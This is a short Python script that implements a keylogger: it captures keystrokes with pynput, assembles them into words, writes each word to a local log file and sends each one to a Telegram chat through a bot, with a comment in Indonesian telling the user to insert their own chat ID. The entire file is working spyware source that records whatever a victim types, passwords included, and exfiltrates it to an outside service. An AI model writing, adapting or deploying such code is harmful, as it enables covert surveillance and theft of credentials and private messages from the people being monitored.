from pynput import keyboard
import logging
import os
import lib.telegram as telegram
from dotenv import load_dotenv

load_dotenv()

buffer = ""

log_dir = "logs"
if not os.path.exists(log_dir):
    os.makedirs(log_dir)
    
# initialize Telegram sender
bot = telegram.SendToTelegram(chat_id=os.getenv("CHAT_ID"))  # ganti dengan chat ID kamu

logging.basicConfig(
    filename=os.path.join(log_dir, "keylog.txt"),
    level=logging.DEBUG,
    format='%(asctime)s: %(message)s'
)

def on_press(key):
    global buffer

    try:
        buffer += key.char

    except AttributeError:
        if key == keyboard.Key.space or key == keyboard.Key.enter:
            if buffer.strip():
                logging.info(f"WORD: {buffer}")
                bot.send_message(f"WORD: {buffer}")
            buffer = ""

        elif key == keyboard.Key.backspace:
            buffer = buffer[:-1]

def on_release(key):
    if key == keyboard.Key.esc:
        return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()